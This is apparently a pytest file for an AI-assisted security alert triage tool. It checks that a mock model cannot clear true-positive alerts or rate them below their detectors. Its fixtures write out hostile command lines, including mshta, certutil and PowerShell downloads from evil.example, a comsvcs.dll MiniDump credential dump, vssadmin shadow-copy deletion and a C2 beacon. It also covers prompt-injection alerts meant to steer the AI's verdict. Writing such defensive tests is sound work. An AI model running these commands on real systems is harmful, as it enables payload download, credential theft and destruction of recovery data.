from __future__ import annotations

from typing import Any

import pytest

from bishop.eval.corpus import load_corpus
from bishop.graph import build_graph, build_runtime, initial_state, runtime_config
from bishop.models import MockModel, ModelResponse
from bishop.schema import Alert, Device, Principal, Process, VerdictLabel
from bishop.schema.alert import NetworkConnection, RegistryChange, ScheduledTask

from .conftest import T0, make_alert

CORPUS = {item.alert_id: item for item in load_corpus()}
CLEARING = ("benign_true_positive", "false_positive")


class Clears(MockModel):
    def __init__(self, label: str, *, cite: bool = True, omit: str = "credential_dumping") -> None:
        super().__init__()
        self.label = label
        self.cite = cite
        self.omit = omit

    def complete(self, **request: Any) -> ModelResponse:
        response = super().complete(**request)
        if request["task"] == "synthesise":
            response.data = {**response.data, "label": self.label, "confidence": 0.95}
        elif request["task"] == "critique":
            response.data = {**response.data, "confidence_adjustment": 0.0}
        elif request["task"] == "investigate" and not self.cite:
            findings = [f for f in response.data["findings"] if f["detector"] != self.omit]
            response.data = {**response.data, "findings": findings}
        return response


def verdict_for(alerts: list[Alert], model: MockModel) -> VerdictLabel:
    runtime = build_runtime(run_id="grounding", provider=model)
    state = initial_state(run_id="grounding", alerts=alerts, incident_id="INC-G")
    return build_graph().invoke(state, config=runtime_config(runtime))["verdict"].label


def signed(name: str, command_line: str) -> Process:
    return Process(
        name=name,
        path=rf"C:\Windows\System32\{name}",
        command_line=command_line,
        signed=True,
        signer="Microsoft Windows",
    )


def beacon(host: str, ip: str) -> list[NetworkConnection]:
    return [
        NetworkConnection(
            timestamp=T0.replace(minute=minute),
            hostname=host,
            dest_ip=ip,
            dest_port=443,
            bytes_out=890,
            bytes_in=210,
        )
        for minute in range(14, 40)
    ]


@pytest.mark.parametrize("label", CLEARING)
@pytest.mark.parametrize(
    "alert_id", [i for i, item in CORPUS.items() if item.expected_verdict == "true_positive"]
)
def test_no_corpus_true_positive_can_be_cleared_by_the_model(alert_id, label):
    assert verdict_for([CORPUS[alert_id].alert], Clears(label)) is VerdictLabel.ESCALATE


@pytest.mark.parametrize(
    "alert_id", [i for i, item in CORPUS.items() if item.expected_verdict in CLEARING]
)
def test_every_legitimate_corpus_case_can_still_be_cleared(alert_id):
    label = CORPUS[alert_id].expected_verdict
    assert verdict_for([CORPUS[alert_id].alert], Clears(label)) == label


@pytest.mark.parametrize("label", CLEARING)
def test_an_uncited_finding_still_has_to_be_covered(label):
    alert = CORPUS["TP-01-credential-dumping"].alert
    assert verdict_for([alert], Clears(label, cite=False)) is VerdictLabel.ESCALATE


@pytest.mark.parametrize("label", CLEARING)
@pytest.mark.parametrize(
    "alert",
    [
        make_alert(
            process=signed("mshta.exe", "mshta.exe http://files.evil.example/a.hta"),
        ),
        make_alert(
            process=signed(
                "certutil.exe",
                "certutil.exe -urlcache -split -f http://evil.example/a.exe "
                r"C:\x\artifacts.corp.internal",
            ),
        ),
        make_alert(
            principal=Principal(username="svc_intune", domain="CORP"),
            process=signed(
                "rundll32.exe",
                r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 x.dmp full",
            ),
        ),
        make_alert(
            process=signed("svchost.exe", "svchost.exe -k netsvcs"),
            connections=beacon("intake.monitoring.example", "192.0.2.50")
            + beacon("c2.evil.example", "203.0.113.77"),
        ),
    ],
    ids=["lolbin-url", "destination-as-filename", "account-out-of-function", "second-beacon"],
)
def test_partial_context_does_not_clear_an_alert(alert, label):
    assert verdict_for([alert], Clears(label)) is VerdictLabel.ESCALATE


@pytest.mark.parametrize("label", CLEARING)
def test_context_on_one_alert_does_not_clear_another(label):
    alerts = [
        CORPUS["FP-06-monitoring-beacon"].alert,
        CORPUS["TP-01-credential-dumping"].alert,
    ]
    assert verdict_for(alerts, Clears(label)) is VerdictLabel.ESCALATE


def program(name: str, command_line: str) -> Process:
    return Process(
        name=name,
        path=rf"C:\Program Files\Vendor\{name}",
        command_line=command_line,
        signed=True,
        signer="Microsoft Corporation",
    )


def as_user(username: str, host: str, process: Process, **fields: Any) -> Alert:
    return make_alert(
        principal=Principal(username=username, domain="CORP"),
        device=Device(hostname=host, ip="10.20.30.40"),
        process=process,
        **fields,
    )


def net_add(group: str) -> Process:
    return signed("net.exe", f'net localgroup "{group}" CORP\\x.y /add')


def backup(command_line: str, *, username: str = "svc_veeam") -> Alert:
    return as_user(username, "SRV-BACKUP-01", program("7z.exe", command_line))


def scheduled(username: str, host: str, target: str) -> Alert:
    return as_user(
        username,
        host,
        signed(
            "schtasks.exe",
            f"schtasks /create /tn PatchWindow-Mar2026 /sc once /st 23:00 /tr {target}",
        ),
        scheduled_tasks=[ScheduledTask(name="PatchWindow-Mar2026", action=target)],
    )


PATCH = r"C:\Program Files\Contoso\Patch\apply.ps1"
RED_HOST = Device(hostname="WKSTN-RT-03", ip="10.99.0.13")
DUMP = signed("rundll32.exe", r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 6 x.dmp")

BEYOND_GRANT = {
    "veeam-into-public": backup(r"7z.exe a C:\Users\Public\out.7z \\fileserver\shares"),
    "veeam-into-profile": backup(r"7z.exe a C:\Users\bob\out.7z \\fileserver\shares"),
    "veeam-encrypted": backup(r"7z.exe a -pSecret D:\Backups\out.7z \\fileserver\shares"),
    "veeam-reads-backups": backup(r"7z.exe a C:\Users\bob\out.7z D:\Backups\a.7z"),
    "veeam-chained": backup(r"7z.exe a D:\Backups\a.7z x & 7z.exe a C:\Users\bob\b.7z x"),
    "signature-only-archive": backup(r"7z.exe a C:\Users\bob\out.7z x", username="j.okafor"),
    "intune-other-group": as_user("svc_intune", "WKSTN-NEW-12", net_add("Backup Operators")),
    "intune-on-server": as_user("svc_intune", "SRV-APP-09", net_add("Administrators")),
    "helpdesk-group": as_user("svc_helpdesk", "WKSTN-042", net_add("Administrators")),
    "window-public-target": scheduled("p.almeida-adm", "SRV-APP-09", r"C:\Users\Public\a.exe"),
    "window-other-actor": scheduled("j.okafor", "SRV-APP-09", PATCH),
    "window-other-host": scheduled("p.almeida-adm", "WKSTN-042", PATCH),
    "admin-run-key": as_user(
        "p.almeida-adm",
        "SRV-APP-09",
        signed("cmd.exe", "cmd.exe /c echo"),
        registry_changes=[
            RegistryChange(
                key=r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
                value_name="u",
                value_data=r"C:\Users\Public\a.exe",
            )
        ],
    ),
    "red-team-destroys-recovery": make_alert(
        device=RED_HOST, process=signed("vssadmin.exe", "vssadmin delete shadows /all /quiet")
    ),
    "red-team-address-only": make_alert(
        device=Device(hostname="WKSTN-042", ip="10.99.0.13"), process=DUMP
    ),
    "red-team-name-only": make_alert(
        device=Device(hostname="WKSTN-RT-03", ip="10.20.30.40"), process=DUMP
    ),
}


@pytest.mark.parametrize("label", CLEARING)
@pytest.mark.parametrize("alert", BEYOND_GRANT.values(), ids=BEYOND_GRANT.keys())
def test_authority_does_not_reach_beyond_its_grant(alert, label):
    assert verdict_for([alert], Clears(label)) is VerdictLabel.ESCALATE


WITHIN_GRANT = {
    "veeam": backup(r"7z.exe a D:\Backups\n.7z \\fileserver\shares"),
    "intune": as_user("svc_intune", "WKSTN-NEW-12", net_add("Administrators")),
    "window": scheduled("p.almeida-adm", "SRV-APP-09", PATCH),
    "red-team": make_alert(device=RED_HOST, process=DUMP),
}


@pytest.mark.parametrize("alert", WITHIN_GRANT.values(), ids=WITHIN_GRANT.keys())
def test_authority_still_reaches_its_grant(alert):
    label = VerdictLabel.BENIGN_TRUE_POSITIVE
    assert verdict_for([alert], Clears(label)) is label


class Downplays(Clears):
    def complete(self, **request: Any) -> ModelResponse:
        response = super().complete(**request)
        if request["task"] == "synthesise":
            response.data = {**response.data, "assessed_severity": "informational"}
        return response


def severity_for(alert: Alert, model: MockModel) -> str:
    runtime = build_runtime(run_id="severity", provider=model)
    state = initial_state(run_id="severity", alerts=[alert], incident_id="INC-S")
    result = build_graph().invoke(state, config=runtime_config(runtime))
    return str(result["verdict"].assessed_severity)


@pytest.mark.parametrize("label", ["escalate", "true_positive", "false_positive"])
@pytest.mark.parametrize(
    "alert_id", ["TP-01-credential-dumping", "INJ-01-cmdline-verdict-steer", "TP-07-mfa-fatigue"]
)
def test_the_model_cannot_rate_an_open_alert_below_its_detectors(alert_id, label):
    assert severity_for(CORPUS[alert_id].alert, Downplays(label)) == "high"


@pytest.mark.parametrize("label", ["escalate", "true_positive"])
def test_uncited_detectors_still_set_the_severity_floor(label):
    alert = CORPUS["TP-07-mfa-fatigue"].alert
    assert severity_for(alert, Downplays(label, cite=False, omit="mfa_fatigue")) == "high"


def test_an_injection_alone_is_never_rated_informational():
    alert = CORPUS["INJ-02-encoded-fence-break"].alert
    assert severity_for(alert, Downplays("escalate")) == "medium"


def test_a_cleared_alert_keeps_the_rating_it_was_given():
    alert = CORPUS["FP-06-monitoring-beacon"].alert
    assert severity_for(alert, Downplays("false_positive")) == "informational"


class Doubted(Downplays):
    def complete(self, **request: Any) -> ModelResponse:
        response = super().complete(**request)
        if request["task"] == "critique":
            response.data = {**response.data, "confidence_adjustment": -0.9}
        return response


def test_a_clearance_the_critic_withdraws_gets_the_floor():
    alert = CORPUS["BTP-01-sanctioned-pentest"].alert
    assert severity_for(alert, Doubted("benign_true_positive")) == "high"


def powershell(arguments: str) -> Alert:
    return make_alert(process=signed("powershell.exe", f"powershell.exe {arguments}"))


@pytest.mark.parametrize("label", CLEARING)
@pytest.mark.parametrize(
    "arguments",
    [
        "(New-Object Net.WebClient).DownloadString('http://evil.example/a')",
        "(New-Object Net.WebClient).DownloadFile('http://evil.example/a','a.exe')",
        "Invoke-WebRequest http://evil.example/a -OutFile a.exe",
        "iex($payload)",
        "-enc ????",
        "-w hidden -File a.ps1",
    ],
)
def test_a_signature_does_not_clear_a_hostile_tell(arguments, label):
    assert verdict_for([powershell(arguments)], Clears(label)) is VerdictLabel.ESCALATE


def test_a_signature_still_clears_a_policy_switch():
    alert = powershell(r"-ExecutionPolicy Bypass -File C:\Scripts\a.ps1")
    label = VerdictLabel.FALSE_POSITIVE
    assert verdict_for([alert], Clears(label)) is label


class Silent(Clears):
    def complete(self, **request: Any) -> ModelResponse:
        response = super().complete(**request)
        if request["task"] == "investigate":
            response.data = {**response.data, "findings": []}
        return response


@pytest.mark.parametrize(
    "alert_id", [i for i, item in CORPUS.items() if item.expected_verdict == "true_positive"]
)
def test_a_detected_true_positive_stands_when_nothing_is_cited(alert_id):
    alert = CORPUS[alert_id].alert
    assert verdict_for([alert], Silent("true_positive")) is VerdictLabel.TRUE_POSITIVE


@pytest.mark.parametrize("alert_id", ["FP-03-vpn-geo-shift", "FP-07-cdn-dns"])
def test_a_true_positive_with_nothing_detected_is_still_escalated(alert_id):
    alert = CORPUS[alert_id].alert
    assert verdict_for([alert], Silent("true_positive")) is VerdictLabel.ESCALATE


def test_an_uncited_detection_still_gets_its_containment():
    runtime = build_runtime(run_id="uncited", provider=Silent("true_positive"))
    alert = CORPUS["TP-01-credential-dumping"].alert
    state = initial_state(run_id="uncited", alerts=[alert], incident_id="INC-U")
    result = build_graph().invoke(state, config=runtime_config(runtime))

    actions = {str(a.action_type) for a in result["response_plan"].actions}

    assert "isolate_host" in actions
